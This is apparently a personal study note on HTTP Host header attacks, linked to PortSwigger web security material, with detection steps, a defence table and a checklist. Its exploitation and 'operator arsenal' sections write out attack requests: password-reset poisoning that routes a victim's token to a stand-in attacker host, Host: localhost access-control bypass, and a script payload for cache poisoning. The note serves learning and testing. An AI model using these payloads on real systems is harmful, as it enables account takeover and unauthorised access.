# 🏠 HTTP Host Header Attacks
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** The app trusts the `Host` header (or `X-Forwarded-Host`) and reflects/uses it in security-sensitive logic.
>
> **FLOW:** TAMPER Host → OBSERVE REFLECTION/ROUTING → POISON RESET LINKS / CACHE / ACCESS → EXPLOIT
>
> **PRIMARY CHECKS:** change `Host:` · inject `X-Forwarded-Host:` · duplicate/absolute-URI tricks
>
> **GOAL:** Password-reset poisoning, cache poisoning, SSRF/routing abuse, auth bypass.

---

## 🎯 OBJECTIVE

The `Host` header is attacker-controlled, yet apps use it to build absolute URLs (password-reset links!), route requests, or make trust decisions. Change it and see where it surfaces — the highest-value outcome is **password-reset poisoning**, where the reset email links to *your* host carrying the victim's token.

---

# 🔎 01 — DETECTION

> [!CHECK]
> In Repeater, change `Host` to an arbitrary value and see if the app:
> - still responds normally (doesn't validate Host) and **reflects** it in the body/links
> - honours `X-Forwarded-Host` / `X-Host` / `X-Forwarded-Server` overrides
> - routes differently (internal vhosts)

```http
Host: evil.com
X-Forwarded-Host: evil.com
```

---

# 💥 02 — EXPLOITATION

## Password-reset poisoning (the big one)
> [!WHEN]
> Reset email builds the link from the `Host` header.
```http
POST /forgot-password HTTP/1.1
Host: evil.com
...
username=victim
```
Victim's email now contains `https://evil.com/reset?token=...` → they click → **token lands on your server** → reset their password.

## Routing / vhost & SSRF-style access
```text
Host: localhost            → reach internal/admin vhost
Host: 192.168.0.1          → internal routing
Absolute request URI + Host: GET https://evil.com/ HTTP/1.1 (desync front-ends)
Duplicate Host headers / Host line with port / indented header (ambiguous parsing)
```

## Web cache poisoning via Host
> [!WHEN]
> `Host`/`X-Forwarded-Host` is reflected and the response is cacheable → poison other users (see [[☠️ Web-Cache-Poisoning]]).
```http
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com"><script>alert(1)</script>
```

## Access-control bypass
```text
Host: localhost            → "internal only" admin panel believes you're local
```

---

# 🧪 03 — VERIFICATION

> [!SUCCESS]
> The injected host appears in reset links/emails or cached responses, or a `Host: localhost` grants access to a restricted area. For reset poisoning, confirm the token is delivered to your server.

---

# 🛡️ 04 — DEFENSE

| Control | Why |
|---|---|
| Don't use `Host` for security logic | Build URLs from a configured, trusted domain |
| Validate `Host` against allowlist | Reject unknown hosts early |
| Ignore `X-Forwarded-Host` unless trusted | Only honour from known proxies |
| Reject ambiguous requests | Duplicate Host / absolute URI at the edge |

---

# ⚡ 05 — QUICK REFERENCE

| Attack | Header move |
|---|---|
| Reset poisoning | `Host: evil.com` on forgot-password |
| Override | `X-Forwarded-Host: evil.com` |
| Internal access | `Host: localhost` |
| Cache poison | reflected `X-Forwarded-Host` + cacheable response |
| Desync | absolute URI / duplicate Host |

---

# 🧠 06 — MUST REMEMBER

> [!ABSTRACT]
> **The `Host` header is user input — never trust it.** Its flagship abuse is **password-reset poisoning**: if the reset link is built from `Host`, you redirect the victim's token to yourself. Always test the plain `Host` swap *and* the `X-Forwarded-Host` override, since apps often honour the latter even when they validate the former.

---

# 🧰 OPERATOR ARSENAL

### Header variants to try
```http
Host: evil.oast.site
X-Forwarded-Host: evil.oast.site
X-Host: evil.oast.site
X-Forwarded-Server: evil.oast.site
Host: target.com
 Host: evil.oast.site          (duplicate / indented — ambiguous parsing)
Host: target.com:evil.oast.site
```
### Reset-poisoning PoC
```http
POST /forgot-password HTTP/1.1
Host: oast.site
X-Forwarded-Host: oast.site

csrf=...&username=victim         # reset link → oast.site/reset?token=VICTIM_TOKEN
```
### Internal access
```http
Host: localhost          Host: 127.0.0.1          Host: internal-admin
```

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] Does the app validate `Host`? reflect it? honour `X-Forwarded-Host`?
> - [ ] Password-reset link built from Host? → poison it
> - [ ] `Host: localhost` → internal/admin access
> - [ ] Reflected + cacheable → cache poisoning (see ☠️ note)
> - [ ] Ambiguous Host (dup/absolute-URI) → routing/desync

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
